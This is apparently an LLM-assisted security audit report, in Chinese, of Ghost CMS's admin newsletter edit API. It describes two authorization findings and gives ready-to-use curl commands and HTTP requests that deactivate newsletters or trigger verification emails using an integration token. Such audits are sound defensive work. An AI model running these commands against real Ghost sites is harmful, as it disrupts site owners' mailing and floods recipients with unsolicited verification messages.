# 接口审计报告

## 1. 审计入口
- 审计函数：`api.newsletters.edit`
- 路由/URL：`PUT /ghost/api/admin/newsletters/:id`
- 文件位置：
  - [routes.js](/Users/lometsj/Documents/llm_tool/Ghost/ghost/core/core/server/web/api/endpoints/admin/routes.js):380
  - [newsletters.js](/Users/lometsj/Documents/llm_tool/Ghost/ghost/core/core/server/api/endpoints/newsletters.js):76
- 认证要求：`mw.authAdminApi`

## 2. 外部输入列表

| 输入点 | 参数名 | 来源位置 | 类型/格式 | 是否可控 | 备注 |
|---|---|---|---|---|---|
| 路径参数 | `id` | URL Path | Newsletter ID | 是 | 目标 newsletter |
| 请求体 | `newsletters[0].*` | JSON body | mixed | 是 | newsletter 更新字段 |
| 查询参数 | `include` | Query string | string | 是 | 响应扩展 |
| 请求头 | `Authorization` | Header | `Ghost <jwt>` | 是 | integration token 可用 |

## 3. 数据流分析
1. 路由在 [routes.js](/Users/lometsj/Documents/llm_tool/Ghost/ghost/core/core/server/web/api/endpoints/admin/routes.js):380 注册：`router.put('/newsletters/:id', mw.authAdminApi, http(api.newsletters.edit));`
2. `tokenPermissionCheck` 对 `newsletters PUT` 放行 integration token。
3. endpoint 在 [newsletters.js](/Users/lometsj/Documents/llm_tool/Ghost/ghost/core/core/server/api/endpoints/newsletters.js):76：
   - 要求 `options.id`
   - 调用 `newslettersService.edit(frame.data.newsletters[0], frame.options)`
4. `NewslettersService.edit()` 在 [newsletters-service.js](/Users/lometsj/Documents/llm_tool/Ghost/ghost/core/core/server/services/newsletters/newsletters-service.js):194：
   - 先读取原 newsletter
   - 清理/校验需要邮件验证的属性
   - 当 inactive -> active 时检查数量限制
   - 调用 `NewsletterModel.edit(cleanedAttrs, options)`
   - 加载最新模型
   - 对待验证邮箱属性发送验证 magic link
5. 这意味着该接口可同时修改 newsletter 状态、发件地址相关属性和部分内容属性。

## 4. 漏洞列表

### 漏洞 1: integration token 可修改 newsletter 配置和启停状态
- 结论：存在
- 漏洞等级：高
- 漏洞原理：
  `PUT /newsletters/:id` 直接影响邮件资产状态和配置，但仍被 integration token allowlist 放行。攻击者可借此启用/停用 newsletter、调整配置，破坏邮件触达链路。
- 漏洞触发数据流：
  `PUT /ghost/api/admin/newsletters/:id`
  -> `tokenPermissionCheck` 放行 `newsletters PUT`
  -> `api.newsletters.edit`
  -> `NewslettersService.edit`
  -> `NewsletterModel.edit(cleanedAttrs)`
- 漏洞触发 URL 参数构造：
```http
PUT /ghost/api/admin/newsletters/64f0newsletter0123456789ab HTTP/1.1
Host: target
Authorization: Ghost INTEGRATION_TOKEN
Content-Type: application/json

{
  "newsletters": [{
    "status": "inactive"
  }]
}
```
- 漏洞利用脚本或命令行：
```bash
curl -i -X PUT \
  -H 'Authorization: Ghost INTEGRATION_TOKEN' \
  -H 'Content-Type: application/json' \
  'https://target/ghost/api/admin/newsletters/64f0newsletter0123456789ab' \
  --data '{"newsletters":[{"status":"inactive"}]}'
```
- 影响：
  可停掉关键 newsletter、扰乱成员触达和营销流程。
- 利用前提：
  需要有效 integration token。
- 现有防护：
  active newsletter 数量变化受 `limitService` 约束。
- 绕过/失败原因分析：
  数量限制不影响单个高价值 newsletter 被停用或改配。

### 漏洞 2: sender/reply-to 更新会触发验证邮件链路，具备配置探测与消息触发面
- 结论：存在
- 漏洞等级：中
- 漏洞原理：
  对发件地址类属性的修改会先经过 `prepAttrsForEmailVerification`，需要验证时发送 magic link 邮件。攻击者既可借此探测允许的邮件域策略，也可对可控邮箱反复触发验证消息。
- 漏洞触发数据流：
  sender attr change
  -> `prepAttrsForEmailVerification`
  -> `emailsToVerify`
  -> `respondWithEmailVerification`
  -> `sendEmailVerificationMagicLink`
- 漏洞触发 URL 参数构造：
```http
PUT /ghost/api/admin/newsletters/64f0newsletter0123456789ab HTTP/1.1
Host: target
Authorization: Ghost TOKEN
Content-Type: application/json

{
  "newsletters": [{
    "sender_email": "probe@example.com"
  }]
}
```
- 漏洞利用脚本或命令行：
```bash
curl -i -X PUT \
  -H 'Authorization: Ghost TOKEN' \
  -H 'Content-Type: application/json' \
  'https://target/ghost/api/admin/newsletters/64f0newsletter0123456789ab' \
  --data '{"newsletters":[{"sender_email":"probe@example.com"}]}'
```
- 影响：
  可探测邮件安全策略并触发验证邮件。
- 利用前提：
  需要 token。
- 现有防护：
  `emailAddressService` 会拒绝不允许地址。
- 绕过/失败原因分析：
  这是业务滥用面，与授权面过宽叠加后风险更大。

## 5. 待验证点
- integration token 能否修改 `feedback_enabled`、`sender_reply_to`、`sender_name` 等字段。

## 6. 结论
这是 newsletter 资产面的高影响写接口。核心问题是 integration token 可直接修改邮件配置和启停状态。
